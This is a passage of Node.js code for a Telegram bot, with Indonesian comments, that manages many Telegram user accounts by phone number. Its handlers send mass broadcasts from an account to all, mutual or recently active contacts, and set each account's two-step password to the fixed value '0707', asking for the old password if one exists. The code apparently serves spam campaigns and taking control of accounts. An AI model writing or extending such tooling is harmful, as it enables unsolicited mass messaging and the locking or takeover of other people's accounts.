      `✅ <b>Broadcast Selesai</b>\n📱 Nomor: <code>${phone}</code>\n📊 Terkirim: ${sent}/${targets.length}`,
      { parse_mode: "HTML" },
    );

    // 2. Reset state agar user tidak terjebak di mode broadcast
    s.step = "ACCOUNT_MENU"; // Kembalikan ke step menu
    s.broadcastMessage = null;

    // 3. Langsung tampilkan menu akun (User tidak perlu /start lagi)
    await sendAccountMenu(ctx, false, s.page || 1);
  } catch (error) {
    await ctx.reply("❌ Terjadi kesalahan: " + error.message);
  } finally {
    // 4. Putus koneksi di background (akhir sekali)
    // Gunakan setTimeout agar tidak mengganggu pengiriman pesan menu di atas
    setTimeout(async () => {
      await disconnectClient(phone).catch(() => {});
    }, 1000);
  }
}

bot.action("bc_all", async (ctx) => {
  const s = getState(ctx.from.id);
  const phone = s.account; // 🔒 KUNCI DI SINI

  await ctx.answerCbQuery();
  await ctx.reply("🚀 Broadcast ke semua kontak dimulai");

  startBroadcastJob(ctx, "all", phone);
});

bot.action("bc_mutual", async (ctx) => {
  const s = getState(ctx.from.id);
  const phone = s.account;

  await ctx.answerCbQuery();
  await ctx.reply("🚀 Broadcast ke kontak mutual dimulai");

  startBroadcastJob(ctx, "mutual", phone);
});

bot.action("bc_active7", async (ctx) => {
  const s = getState(ctx.from.id);
  const phone = s.account;

  await ctx.answerCbQuery();
  await ctx.reply("🚀 Broadcast ke kontak aktif 7 hari dimulai");

  startBroadcastJob(ctx, "active7", phone);
});

bot.action("bc_cancel", async (ctx) => {
  const s = getState(ctx.from.id);
  s.step = null;
  s.broadcastMessage = null;
  await ctx.answerCbQuery("Dibatalkan");
  await sendAccountMenu(ctx, true, s.page || 1);
});

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

bot.action("cancel", async (ctx) => {
  const s = getState(ctx.from.id);

  // 1) biar tombol nggak loading
  await ctx.answerCbQuery("Dibatalkan");

  // reset state
  s.step = "ACCOUNT_MENU";
  s.nonMutualTargets = null;

  // 2) kirim notif dulu
  const sent = await ctx.reply("❌ Proses dibatalkan.");

  // 3) tunggu sebentar lalu hapus notif
  await sleep(1500);
  await ctx.telegram
    .deleteMessage(ctx.chat.id, sent.message_id)
    .catch(() => {});

  // 4) balik ke list nomor (edit message yang sedang ditampilkan)
  //    pakai sendAccountMenu versi kamu yang sudah safeEditText
  await sendAccountMenu(ctx, true, s.page || 1);
});

bot.action(/action_set2fa:(.+)/, async (ctx) => {
  const s = getState(ctx.from.id);
  const phone = ctx.match[1];
  await ctx.answerCbQuery("Mengatur 2FA ke 0707...");

  try {
    const result = await set2FA0707(await loadClient(phone), phone);

    if (result.success) {
      s.step = null;
      s.set2faPhone = null;
      await ctx.reply(`2FA untuk ${phone} berhasil diatur ke "0707".`);
    } else if (shouldPromptManual2FA(result.error)) {
      s.step = "WAIT_SET2FA_OLD_PASSWORD";
      s.set2faPhone = phone;
      await ctx.reply(
        `2FA lama terdeteksi untuk ${phone}.\nKirim password lama akun ini untuk lanjut, atau ketik BATAL.`,
      );
    } else {
      await ctx.reply(`Gagal mengatur 2FA untuk ${phone}: ${result.error}`);
    }
  } catch (e) {
    await ctx.reply(`Terjadi kesalahan saat mengatur 2FA: ${e.message}`);
  }
});

/* ================= LAUNCH BOT ================= */
/* ================= START ================= */
bot.launch().then(() => {
  console.log("🤖 Bot siap & stabil");
});
